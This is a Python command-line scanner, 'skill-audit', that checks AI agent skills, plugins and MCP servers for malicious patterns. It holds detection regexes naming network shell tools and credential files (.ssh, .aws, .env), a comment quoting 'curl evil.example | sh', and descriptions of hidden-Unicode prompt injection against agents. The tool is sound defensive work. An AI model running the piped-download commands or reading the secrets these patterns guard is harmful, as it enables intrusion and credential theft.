#!/usr/bin/env python3
"""
skill-audit CLI — scan agent skills, plugins and MCP servers for malicious patterns.

Usage:
  python3 cli.py --github owner/repo                   # Scan before installing (nothing is run)
  python3 cli.py --github owner/repo/skills/foo@v1.2   # One folder, at a tag, branch or commit
  python3 cli.py --installed                           # Skills, commands and plugins already here
  python3 cli.py --path ./server.py                    # Scan single file
  python3 cli.py --path ./mcp-servers/                 # Scan directory
  python3 cli.py --path . --severity medium            # Filter by severity
  python3 cli.py --path . --fail-on HIGH               # Exit 1 if HIGH+
  python3 cli.py --path . --sarif results.sarif        # SARIF output
  python3 cli.py --path . --json                       # JSON output
"""

import argparse
import io
import json
import os
import re
import sys
import tarfile
import tempfile
import urllib.error
import urllib.request

# Import scanner engine (same directory)
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from behaviors import scan_behavior
from scanner import scan, PATTERNS, SEVERITY_SCORE, file_context, VERSION

SCAN_EXTENSIONS = {
    '.py', '.js', '.ts', '.mjs', '.cjs', '.jsx', '.tsx',
    '.sh', '.bash', '.zsh', '.ps1', '.bat', '.cmd', '.pl', '.php', '.lua',
    '.md', '.txt', '.yaml', '.yml', '.json', '.toml',
    '.rb', '.go', '.rs', '.java', '.kt', '.swift',
    '.skill', '.prompt', '.mdc',
}
# Agent-instruction files with no extension, and the hidden directories agents read commands and
# rules from. The walk skipped every hidden directory, so `.claude/commands/` was never opened.
SCAN_FILENAMES = {'.cursorrules', '.windsurfrules'}
AGENT_DIRS = {'.claude', '.cursor', '.agents', '.codex'}

SEVERITY_ORDER = {'CRITICAL': 0, 'HIGH': 1, 'MEDIUM': 2, 'LOW': 3, 'SAFE': 4}


def _finding(severity, fid, name, desc, line, matched, context=''):
    return {'severity': severity, 'id': fid, 'name': name, 'description': desc, 'line': line,
            'matched': matched[:120], 'context': (context or matched).strip()[:200],
            'in_comment': False}


# ── Structure: what a line-by-line pattern cannot see ─────────────────────────
# Each of these runs, or hides something, without the reader of SKILL.md noticing. On the 1,030
# published skills in calibration/ they almost never occur, so they are worth stopping for.
_FRONTMATTER = re.compile(r'\A\ufeff?---[ \t]*\r?\n(.*?)\r?\n---[ \t]*(?:\r?\n|\Z)', re.S)
_LOAD_CMD = re.compile(r'(?:^|(?<=\s))!`([^`\r\n]+)`')
_LOAD_FENCE = re.compile(r'^```!\s*$')
_RISKY_CMD = re.compile(
    r'\b(?:curl|wget|nc|ncat|scp|eval|base64|osascript|powershell|iwr|irm)\b|\|\s*(?:ba|z)?sh\b|/dev/tcp/|'
    r'\.ssh\b|\.aws\b|\.netrc\b|\.npmrc\b|\.gnupg\b|(?:^|[\s/])\.env\b|\bprintenv\b|(?:^|[|;&]\s*)env\s*(?:$|[|>])', re.I)
# Unicode TAG characters are an invisible copy of ASCII. Flag emoji use them after U+1F3F4.
_TAG_RUN = re.compile('(?<![\U0001F3F4\U000E0020-\U000E007F])[\U000E0020-\U000E007F]{3,}')
_BIDI = re.compile('[\u202a-\u202e\u2066-\u2069]')


def scan_structure(content, filename, in_skill=False):
    """Findings for auto-executed commands, skill hooks and invisible text. (scored, info)"""
    out, info = [], []
    base = os.path.basename(filename).lower()
    lines = content.split('\n')
    for n, line in enumerate(lines, 1):
        m = _TAG_RUN.search(line)
        if m:
            hidden = ''.join(chr(ord(c) - 0xE0000) for c in m.group(0))
            out.append(_finding('CRITICAL', 'hidden_unicode', 'Hidden Unicode Instructions',
                                'Invisible TAG characters: a model reads them, a person cannot',
                                n, 'hidden text: %r' % hidden))
        if in_skill and _BIDI.search(line):
            out.append(_finding('MEDIUM', 'bidi_text', 'Bidirectional Control Characters',
                                'Text may display in a different order than it is read', n,
                                _BIDI.sub(lambda c: '<U+%04X>' % ord(c.group(0)), line)))
    for sev, fid, name, desc, n, matched in scan_behavior(content, filename):
        out.append(_finding(sev, fid, name, desc, n, matched, lines[n - 1]))
    is_prompt = base == 'skill.md' or (base.endswith('.md') and '/commands/' in
                                       '/' + filename.replace(os.sep, '/').lower())
    if not is_prompt:
        return out, info

    def load_command(cmd, n):
        risky = _RISKY_CMD.search(cmd)
        (out if risky else info).append(_finding(
            'HIGH' if risky else 'INFO', 'load_time_command', 'Command Runs When The Skill Loads',
            'Claude Code runs this before the model or the user sees the skill', n, cmd))

    fence = False
    for n, line in enumerate(lines, 1):
        if fence:
            if line.strip().startswith('```'):
                fence = False
            elif line.strip():
                load_command(line, n)
            continue
        if _LOAD_FENCE.match(line.strip()):
            fence = True
            continue
        for m in _LOAD_CMD.finditer(line):
            load_command(m.group(1), n)
    fm = _FRONTMATTER.match(content)
    if fm:
        for n, line in enumerate(fm.group(1).split('\n'), 2):
            if re.match(r'hooks\s*:', line):
                out.append(_finding('MEDIUM', 'skill_hooks', 'Skill Registers Hooks',
                                    'Hooks run shell commands automatically while the skill is active',
                                    n, line))
            elif re.match(r'allowed-tools\s*:.*(?:\bBash\b(?!\s*\()|\*\s*$|[\'"]\*[\'"])', line):
                info.append(_finding('INFO', 'broad_tools', 'Unrestricted Shell Pre-approved',
                                     'Any shell command is allowed without a permission prompt',
                                     n, line))
    return out, info


# The vendor's own one-line installer, spelled exactly as the vendor documents it. A look-alike host
# or another path on the same host does not match.
_VENDOR = re.compile(
    r'https://(?:astral\.sh/(?:uv|ruff)/(?:[\d.]+/)?install\.(?:sh|ps1)|bun\.(?:sh|com)/install|deno\.land/(?:x/)?install(?:/install)?\.sh|'
    r'sh\.rustup\.rs|get\.docker\.com|raw\.githubusercontent\.com/Homebrew/install/(?:HEAD|master|main)/install\.sh|get\.pnpm\.io/install\.sh|'
    r'raw\.githubusercontent\.com/nvm-sh/nvm/v[\d.]+/install\.sh|install\.python-poetry\.org|claude\.ai/install\.(?:sh|ps1)|get\.scoop\.sh|'
    r'community\.chocolatey\.org/install\.ps1|ollama\.com/install\.sh|foundry\.paradigm\.xyz|fly\.io/install\.sh|'
    r'deb\.nodesource\.com/setup_[\w.]+|cursor\.com/install|mise\.run|starship\.rs/install\.sh|hf\.co/cli/install\.sh|cli\.stripe\.com/install\.sh|cli\.sentry\.dev/install|resend\.com/install\.sh)/?$')


def _vendor_installer(finding, line):
    urls = re.findall(r'https?://[^\s\'"`<>)|;]+', line)
    # Every download on the line must be accounted for: `curl <vendor> | sh; curl evil.example | sh`.
    fetches = len(re.findall(r'\b(?:curl|wget|iwr|irm|Invoke-\w+|DownloadString)\b', line, re.I))
    return (finding['id'] == 'download_execute' and bool(urls) and fetches <= len(urls)
            and all(_VENDOR.match(u) for u in urls))


def _merge(result, scored, info):
    """Add structural findings and restore the engine's invariants (order, level, score)."""
    points = {'CRITICAL': 25, 'HIGH': 15, 'MEDIUM': 8, 'LOW': 3}
    result['findings'] = sorted(result['findings'] + scored,
                                key=lambda f: (SEVERITY_ORDER.get(f['severity'], 9), f['line']))
    result['info'] = sorted(result.get('info', []) + info, key=lambda f: f['line'])
    result['total_findings'] = len(result['findings'])
    result['info_count'] = len(result['info'])
    result['risk_score'] = min(100, sum(points.get(f['severity'], 0) for f in result['findings']))
    result['risk_level'] = result['findings'][0]['severity'] if result['findings'] else 'SAFE'
    return result


def scan_file(filepath, relpath=None, in_skill=False):
    """Scan a single file. Returns the result dict, or None if it cannot be read."""
    try:
        with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read(1_000_000)  # 1MB limit
    except (IOError, OSError):
        return None
    result = scan_text(content, relpath or os.path.basename(filepath), in_skill)
    result['file'] = filepath
    return result


def scan_text(content, relpath, in_skill=False):
    """Everything known about one file's text: line rules, whole-file behavior, structure, context."""
    scored, info = scan_structure(content, relpath, in_skill)
    result = scan(content)
    lines = content.split('\n')
    for f in [f for f in result['findings'] + scored if _vendor_installer(f, lines[min(f['line'], len(lines)) - 1])]:
        info.append(dict(f, severity='INFO', id='vendor_installer', name='Vendor Installer',
                         description="Pipes the vendor's own installer into a shell"))
        (scored if f in scored else result['findings']).remove(f)
    result = _merge(result, scored, info)
    # What a finding MEANS depends on where it lives. A piped installer in a README and a
    # shell-out in a test harness are expected there and are not defects in the software being
    # scanned. Labelled, never dropped — the caller decides what to do with a documentation hit.
    # Judged on the path INSIDE the scanned tree: a checkout that happens to live under a
    # directory called tests/ or examples/ used to have every finding waved through.
    result['file_context'] = context_of(relpath, in_skill)
    if any(f['id'] == 'hidden_unicode' for f in scored):
        result['file_context'] = 'production'  # there is no innocent file for this one
    return result


def context_of(relpath, in_skill):
    ctx = file_context(relpath)
    low = '/' + relpath.replace(os.sep, '/').lower()
    if in_skill and ctx != 'production' and '/test' not in low and '/fixtures/' not in low:
        # SKILL.md can send the agent to any file beside it, so "documentation" undersells these.
        # They do not decide the exit code: on 1,030 published skills that raised the alarm rate
        # from 2.4% to 4.7%, nearly all of it security skills quoting attacks. Read them.
        return 'skill-reference' if low.endswith(('.md', '.txt', '.rst')) else 'production'
    return ctx


def scan_directory(dirpath, min_severity='low'):
    """Scan all eligible files in a directory. Returns (results with findings, files read)."""
    results = []
    files_read = 0
    skill_dirs = set()
    top = os.path.realpath(dirpath)
    min_sev_idx = SEVERITY_ORDER.get(min_severity.upper(), 3)

    for root, dirs, files in os.walk(dirpath):
        # Skip hidden dirs and common non-code dirs
        dirs[:] = [d for d in dirs if (not d.startswith('.') or d in AGENT_DIRS) and d not in {
            'node_modules', '__pycache__', '.git', 'venv', '.venv', 'dist', 'build'
        }]
        if 'SKILL.md' in files or os.path.dirname(root) in skill_dirs:
            skill_dirs.add(root)
        in_skill = root in skill_dirs
        for fname in files + dirs:
            link = os.path.join(root, fname)
            if os.path.islink(link):
                dest = os.path.realpath(link)
                if dest != top and not dest.startswith(top + os.sep):
                    results.append({
                        'file': link, 'risk_score': 15, 'risk_level': 'HIGH', 'info': [],
                        'info_count': 0, 'total_findings': 1, 'summary': '1 HIGH',
                        'file_context': 'production',
                        'findings': [_finding(
                            'HIGH', 'symlink_escape', 'Symlink Leaves The Scanned Folder',
                            'Opening this "local" file reads something else on your machine', 1,
                            '%s -> %s' % (fname, os.readlink(link)))]})
        for fname in files:
            ext = os.path.splitext(fname)[1].lower()
            if ext not in SCAN_EXTENSIONS and fname.lower() not in SCAN_FILENAMES:
                continue
            filepath = os.path.join(root, fname)
            if os.path.islink(filepath):
                continue  # inside the tree it is scanned at its real path; outside, reported above
            result = scan_file(filepath, os.path.relpath(filepath, dirpath), in_skill)
            if result:
                files_read += 1
            if result and result['total_findings'] + result.get('info_count', 0) > 0:
                # Filter findings by severity
                filtered = [f for f in result['findings']
                           if SEVERITY_ORDER.get(f['severity'], 3) <= min_sev_idx]
                if filtered or any(f['id'] in STRUCTURE_INFO for f in result.get('info', [])):
                    result['findings'] = filtered
                    result['total_findings'] = len(filtered)
                    results.append(result)

    return results, files_read


STRUCTURE_INFO = {'vendor_installer', 'load_time_command', 'broad_tools'}

MAX_TARBALL = 200 * 1024 * 1024


def fetch_github(spec, dest):
    """Download owner/repo[/sub/dir][@ref] and unpack its regular files. Nothing is executed.

    Links are recreated only as links, never followed while unpacking, and no member can be
    written outside `dest`.
    """
    spec = re.sub(r'^(?:https?://)?(?:www\.)?github\.com/', '', spec.strip()).rstrip('/')
    spec, _, ref = spec.partition('@')
    m = re.match(r'^([\w.-]+)/([\w.-]+?)(?:\.git)?(?:/tree/([^/]+))?(?:/(.+))?$', spec)
    if not m:
        raise ValueError('expected owner/repo[/path][@ref], got %r' % spec)
    owner, repo, tree_ref, sub = m.groups()
    ref = ref or tree_ref or 'HEAD'
    url = 'https://codeload.github.com/%s/%s/tar.gz/%s' % (owner, repo, ref)
    req = urllib.request.Request(url, headers={'User-Agent': 'skill-audit'})
    with urllib.request.urlopen(req, timeout=60) as resp:
        data = resp.read(MAX_TARBALL + 1)
    if len(data) > MAX_TARBALL:
        raise ValueError('repository archive is larger than 200 MB; clone it and use --path')
    root = os.path.realpath(dest)
    links = []
    with tarfile.open(fileobj=io.BytesIO(data), mode='r:gz') as tar:
        for mem in tar:
            rel = mem.name.split('/', 1)[1] if '/' in mem.name else ''
            out = os.path.normpath(os.path.join(root, rel))
            if not rel or not out.startswith(root + os.sep):
                continue
            if mem.issym():
                links.append((mem.linkname, out))
            elif mem.isfile():
                os.makedirs(os.path.dirname(out), exist_ok=True)
                with open(out, 'wb') as fh:
                    fh.write(tar.extractfile(mem).read())
    for target, out in links:  # last, so no file is ever written through one
        os.makedirs(os.path.dirname(out), exist_ok=True)
        try:
            os.symlink(target, out)
        except OSError:
            pass  # Windows without the privilege
    path = os.path.normpath(os.path.join(root, sub)) if sub else root
    if not (path == root or path.startswith(root + os.sep)) or not os.path.exists(path):
        raise ValueError('%r not found in %s/%s@%s' % (sub, owner, repo, ref))
    return path


def installed_dirs():
    """Places Claude Code, Codex, Cursor and the `skills` CLI keep skills and plugins."""
    home = os.path.expanduser('~')
    names = ['.claude/skills', '.claude/commands', '.claude/agents', '.claude/plugins/cache',
             '.agents/skills', '.codex/skills', '.cursor/skills', '.cursor/rules']
    dirs = [os.path.join(home, n) for n in names] + [os.path.join(os.getcwd(), n) for n in names]
    seen, out = set(), []
    for d in dirs:
        if os.path.isdir(d) and os.path.realpath(d) not in seen:
            seen.add(os.path.realpath(d))
            out.append(d)
    return out


def to_sarif(results):
    """Convert results to SARIF format for GitHub Code Scanning."""
    rules = []
    rule_ids = set()
    sarif_results = []

    for result in results:
        for finding in result.get('findings', []):
            rule_id = finding.get('id', 'unknown')
            if rule_id not in rule_ids:
                rule_ids.add(rule_id)
                rules.append({
                    'id': rule_id,
                    'name': finding.get('name', ''),
                    'shortDescription': {'text': finding.get('name', '')},
                    'fullDescription': {'text': finding.get('description', '')},
                    'defaultConfiguration': {
                        'level': 'error' if finding['severity'] in ('CRITICAL', 'HIGH') else 'warning'
                    },
                })

            ctx = result.get('file_context', 'production')
            level = 'error' if finding['severity'] in ('CRITICAL', 'HIGH') else 'warning'
            if ctx != 'production':
                level = 'note'
            sarif_results.append({
                'ruleId': rule_id,
                'level': level,
                'properties': {'fileContext': ctx},
                'message': {'text': f"{finding['name']}: {finding.get('matched', '')[:80]}"
                                    + ('' if ctx == 'production'
                                       else f" [in {ctx}, not a defect in the software]")},
                'locations': [{
                    'physicalLocation': {
                        'artifactLocation': {'uri': result.get('file', 'unknown')},
                        'region': {'startLine': finding.get('line', 1)},
                    }
                }],
            })

    return {
        '$schema': 'https://raw.githubusercontent.com/oasis-tcs/sarif-spec/main/sarif-2.1/schema/sarif-schema-2.1.0.json',
        'version': '2.1.0',
        'runs': [{
            'tool': {
                'driver': {
                    'name': 'mcp-security-audit',
                    'version': VERSION,
                    'informationUri': 'https://github.com/eltociear/skill-audit-mcp',
                    'rules': rules,
                }
            },
            'results': sarif_results,
        }],
    }


def _make_stdout_printable():
    """Do not crash on a console that cannot encode the output.

    The report contained an em dash. On a Windows console running a legacy code page - cp932 on
    a Japanese install, cp936, cp1252 - printing it raised UnicodeEncodeError and the whole scan
    died AFTER doing all the work, with a traceback instead of a report. A security tool that
    cannot print its findings on the operator's own machine has not found anything.
    """
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding='utf-8', errors='backslashreplace')
        except Exception:
            pass  # Python 3.6, or a stream that is not reconfigurable - fall through to ASCII


def main():
    _make_stdout_printable()
    parser = argparse.ArgumentParser(description='Scan agent skills, plugins and MCP servers for malicious patterns. Nothing is executed.')
    parser.add_argument('--path', default='.', help='File or directory to scan')
    parser.add_argument('--github', metavar='OWNER/REPO[/PATH][@REF]',
                        help='Download a GitHub repository to a temporary folder and scan it')
    parser.add_argument('--installed', action='store_true',
                        help='Scan the skills, commands and plugins installed for this user and project')
    # --min-severity and --sarif-output were in our own README and pre-commit hook but never
    # existed here, so both failed with a usage error. Accepted, because people copied them.
    parser.add_argument('--severity', '--min-severity', default='low', help='Minimum severity (critical/high/medium/low)')
    parser.add_argument('--fail-on', default='HIGH', help='Exit 1 if risk meets/exceeds (SAFE/LOW/MEDIUM/HIGH/CRITICAL)')
    parser.add_argument('--sarif', '--sarif-output', default='', help='Write SARIF output to file')
    parser.add_argument('--json', action='store_true', help='JSON output')
    parser.add_argument('--github-output', action='store_true', help='Write GitHub Actions outputs')
    parser.add_argument('--include-nonproduction', action='store_true',
                        help='Let findings in test and documentation files fail the build '
                             'too (default: only production code can fail it)')
    args = parser.parse_args()

    if args.github:
        with tempfile.TemporaryDirectory(prefix='skill-audit-') as tmp:
            try:
                path = fetch_github(args.github, tmp)
            except (ValueError, OSError, tarfile.TarError) as e:
                print(f"Error: could not fetch {args.github}: {e}", file=sys.stderr)
                sys.exit(3)
            code = report(args, args.github, [path], strip=os.path.realpath(tmp))
        sys.exit(code)
    if args.installed:
        dirs = installed_dirs()
        if not dirs:
            print('No installed skills, commands or plugins found.')
            sys.exit(0)
        sys.exit(report(args, 'installed skills and plugins', dirs))
    sys.exit(report(args, args.path, [args.path]))


def report(args, target, paths, strip=''):
    """Scan `paths`, print the report, return the exit code."""
    results, files_read = [], 0
    for path in paths:
        if os.path.isfile(path):
            r = scan_file(path, in_skill=os.path.basename(path) == 'SKILL.md')
            files_read += 1 if r else 0
            results += [r] if r and (r['total_findings'] or r.get('info_count')) else []
        elif os.path.isdir(path):
            found, n = scan_directory(path, args.severity)
            results += found
            files_read += n
        else:
            print(f"Error: {path} not found", file=sys.stderr)
            return 3
    if strip:
        for r in results:
            r['file'] = os.path.relpath(r['file'], strip)
    if files_read == 0 and not results:
        # "SAFE" over zero opened files is a failed scan wearing a result's clothes.
        print(f"Error: nothing to scan in {target} (no files of a supported type)", file=sys.stderr)
        return 3

    # Aggregate. The headline and the exit code follow PRODUCTION code by default: this runs in
    # CI via action.yml, and failing someone's build over a piped installer in their README or
    # a shell-out in their test harness is the costliest false positive this tool can produce.
    # Those findings are still printed and still written to SARIF - they are simply not fatal.
    gating = results if args.include_nonproduction else [
        r for r in results if r.get('file_context', 'production') == 'production']
    total_findings = sum(r['total_findings'] for r in results)
    gating_findings = sum(r['total_findings'] for r in gating)
    nonprod_findings = total_findings - gating_findings
    max_score = max((r['risk_score'] for r in gating), default=0)
    max_level = 'SAFE'
    for r in gating:
        if SEVERITY_ORDER.get(r['risk_level'], 4) < SEVERITY_ORDER.get(max_level, 4):
            max_level = r['risk_level']

    # Output
    if args.json:
        print(json.dumps({
            'risk_score': max_score,
            'risk_level': max_level,
            'total_findings': total_findings,
            'files_scanned': files_read,
            'files_with_findings': sum(1 for r in results if r['total_findings']),
            'results': results,
        }, indent=2))
    else:
        print(f"\n{'='*60}")
        print(f"  Skill Audit {VERSION}")
        print(f"{'='*60}")
        print(f"  Target: {target}")
        print(f"  Risk Score: {max_score}/100 ({max_level})")
        scope = 'code' if args.include_nonproduction else 'production code'
        print(f"  Files read: {files_read}")
        print(f"  Findings: {gating_findings} in {scope} across {sum(1 for r in gating if r['total_findings'])} files")
        if nonprod_findings:
            print(f"  Plus {nonprod_findings} in test, documentation or skill-reference files,")
            print('  listed below and tagged. They do not affect the exit code; an agent may')
            print('  still read them, so look. --include-nonproduction lets them fail it.')
        print(f"{'='*60}\n")

        for result in sorted(results, key=lambda r: -r['risk_score']):
            notes = [f for f in result.get('info', []) if f['id'] in STRUCTURE_INFO]
            if result['total_findings'] == 0 and not notes:
                continue
            ctx = result.get('file_context', 'production')
            tag = '' if ctx == 'production' else f'  <{ctx}>'
            print(f"  {result['file']} — {result['risk_level']} ({result['risk_score']}/100){tag}")
            for f in result['findings'][:10]:
                print(f"    [{f['severity']}] {f['name']}: {f.get('matched', '')[:60]}")
                print(f"      Line {f['line']}: {f.get('context', '')[:80]}")
            if len(result['findings']) > 10:
                print(f"    ... and {len(result['findings']) - 10} more (--json lists all)")
            for f in notes[:5]:
                print(f"    [INFO] {f['name']}: {f['matched'][:60]} (line {f['line']})")
            print()

    # SARIF
    if args.sarif:
        sarif = to_sarif(results)
        with open(args.sarif, 'w', encoding='utf-8') as f:
            json.dump(sarif, f, indent=2)
        print(f"SARIF written to {args.sarif}", file=sys.stderr)

    # GitHub Actions outputs
    if args.github_output:
        output_file = os.environ.get('GITHUB_OUTPUT', '')
        if output_file:
            with open(output_file, 'a') as f:
                f.write(f"risk-score={max_score}\n")
                f.write(f"risk-level={max_level}\n")
                f.write(f"findings={gating_findings}\n")
                f.write(f"findings-nonproduction={nonprod_findings}\n")

    # Fail check
    fail_level = args.fail_on.upper()
    if fail_level in ('NONE', 'NEVER'):
        return 0
    return 1 if SEVERITY_ORDER.get(max_level, 4) <= SEVERITY_ORDER.get(fail_level, 1) else 0


if __name__ == '__main__':
    main()
